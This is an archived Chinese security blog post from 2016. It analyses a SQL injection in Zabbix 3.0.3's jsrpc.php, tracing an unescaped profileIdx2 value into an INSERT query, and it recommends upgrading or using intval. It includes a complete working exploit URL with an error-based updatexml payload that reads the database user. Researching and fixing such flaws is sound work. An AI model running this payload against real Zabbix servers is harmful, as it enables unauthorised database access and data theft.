---
title: Zabbix SQL注入漏洞分析
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/hacker/167.html
published_at: '2016-08-22'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- hexo
- hexo-theme
- hexo-blog
- zabbix
- sql注入
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:c5a4611cbd05c4436a125e9058c7b298450d6c4398837f0f3931c1918f10c422
---

> **原文标题**：Zabbix SQL注入漏洞分析
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/hacker/167.html>
> **发布日期**：2016-08-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

zabbix sql注入漏洞爆出来已有好几天了，最近忙于安全盒子用户中心的设计，一直没有去研究这个注入，今天早起，闲暇时间写下该文。

## zabbix简介

zabbix是一个基于WEB界面的提供分布式系统监视以及网络监视功能的企业级的开源解决方案。能监视各种网络参数，保证服务器系统的安全运营；并提供灵活的通知机制以让系统管理员快速定位/解决存在的各种问题。

## 影响版本

2.0.x
3.0.x

我这里的分析的版本是3.0.3，据说3.0.4已修复该漏洞。

## 漏洞分析

在`jsrpc.php`中从url中获取了`type`，并且把`$_REQUEST`赋值给了`$data`，相关代码(第24行开始)：

```
$requestType = getRequest('type', PAGE_TYPE_JSON);
if ($requestType == PAGE_TYPE_JSON) {
    $http_request = new CHttpRequest();
    $json = new CJson();
    $data = $json->decode($http_request->body(), true);
}
else {
    $data = $_REQUEST;
}
```

随后40行有一些条件，不满足就会exit，但是很好绕过，代码如下：

```
if (!is_array($data) || !isset($data['method'])
        || ($requestType == PAGE_TYPE_JSON && (!isset($data['params']) || !is_array($data['params'])))) {
    fatal_error('Wrong RPC call to JS RPC!');
}
```

再往下是一个传入`$data['method']`的switch语句，部分代码如下(第46行开始)：

```
switch ($data['method']) {
    case 'host.get':
        $result = API::Host()->get([
            'startSearch' => true,
            'search' => $data['params']['search'],
            'output' => ['hostid', 'host', 'name'],
            'sortfield' => 'name',
            'limit' => 15
        ]);
        break;

    case 'message.mute':
        $msgsettings = getMessageSettings();
        $msgsettings['sounds.mute'] = 1;
        updateMessageSettings($msgsettings);
        break;

    case 'message.unmute':
        $msgsettings = getMessageSettings();
        $msgsettings['sounds.mute'] = 0;
        updateMessageSettings($msgsettings);
        break;

    case 'message.settings':
        $result = getMessageSettings();
        break;
```

第181行传入`CScreenBuilder::getScreen($data);`，代码如下：

```
case 'screen.get':
    $result = '';
    $screenBase = CScreenBuilder::getScreen($data);
    if ($screenBase !== null) {
        $screen = $screenBase->get();

        if ($data['mode'] == SCREEN_MODE_JS) {
            $result = $screen;
        }
        else {
            if (is_object($screen)) {
                $result = $screen->toString();
            }
        }
    }
    break;
```

跟进查看，发现`CScreenBuilder`的构造函数从url中接收了`profileIdx2`赋值给`$this->profileIdx2`并且带入`CScreenBase::calculateTime`执行，代码如下：

```
// calculate time
$this->profileIdx = !empty($options['profileIdx']) ? $options['profileIdx'] : '';
$this->profileIdx2 = !empty($options['profileIdx2']) ? $options['profileIdx2'] : null;
$this->updateProfile = isset($options['updateProfile']) ? $options['updateProfile'] : true;

$this->timeline = CScreenBase::calculateTime([
    'profileIdx' => $this->profileIdx,
    'profileIdx2' => $this->profileIdx2,
    'updateProfile' => $this->updateProfile,
    'period' => !empty($options['period']) ? $options['period'] : null,
    'stime' => !empty($options['stime']) ? $options['stime'] : null
]);
```

跟进`calculateTime`函数，461行对`CProfile`进行了更新，但是并没有进行SQL查询：

```
if ($options['updateProfile'] && !empty($options['profileIdx'])) {
    CProfile::update($options['profileIdx'].'.period', $options['period'], PROFILE_TYPE_INT, $options['profileIdx2']);
}
```

然而最终造成SQL注入的是最后一行：

```
require_once dirname(__FILE__).'/include/page_footer.php';
```

这个文件里第38行对`CProfile`进行了更新，代码如下：

```
if (CProfile::isModified()) {
    DBstart();
    $result = CProfile::flush();
    DBend($result);
}
```

跟进`CProfile::flush()`，把数据进行了遍历然后带入`self::insertDB()`：

```
public static function flush() {
    $result = false;

    if (self::$profiles !== null && self::$userDetails['userid'] > 0 && self::isModified()) {
        $result = true;

        foreach (self::$insert as $idx => $profile) {
            foreach ($profile as $idx2 => $data) {
                $result &= self::insertDB($idx, $data['value'], $data['type'], $idx2);
            }
        }

        ksort(self::$update);
        foreach (self::$update as $idx => $profile) {
            ksort($profile);
            foreach ($profile as $idx2 => $data) {
                $result &= self::updateDB($idx, $data['value'], $data['type'], $idx2);
            }
        }
    }

    return $result;
}
```

跟进`self::insertDB()`即可看到`$idx2`没有过滤带入SQL查询：

```
private static function insertDB($idx, $value, $type, $idx2) {
    $value_type = self::getFieldByType($type);

    $values = [
        'profileid' => get_dbid('profiles', 'profileid'),
        'userid' => self::$userDetails['userid'],
        'idx' => zbx_dbstr($idx),
        $value_type => zbx_dbstr($value),
        'type' => $type,
        'idx2' => $idx2
    ];

    return DBexecute('INSERT INTO profiles ('.implode(', ', array_keys($values)).') VALUES ('.implode(', ', $values).')');
}
```

最后的`DBexecute()`里面也只是调用了`mysqli_query`执行sql而已。

至此，SQL注入形成。

然后构造语句，满足各种条件，让程序按照逻辑进入该出，即可注入：

```
http://localhost:8080/jsrpc.php?sid=111&type=3&method=screen.get&timestamp=111&mode=111&screenid=&groupid=&hostid=0&pageFile=111&profileIdx=web.item.graph&profileIdx2=1%20xor(select%20updatexml(1,concat(0x7e,(select%20user()),0x7e),1))&updateProfile=true&screenitemid=&period=1&stime=1&resourcetype=17&itemids=1&action=1&filter=&filter_task=&mark_color=1
```

注入效果如图：

![2567646603](./images/01.webp)

这里是insert注入，而且没有单引号，直接使用`xor()`在里面用任意报错注入语句即可注入。

## 修复建议

- 升级版本至3.0.4
- 使用`intval`函数过滤`insertDB`中的`$idx2`
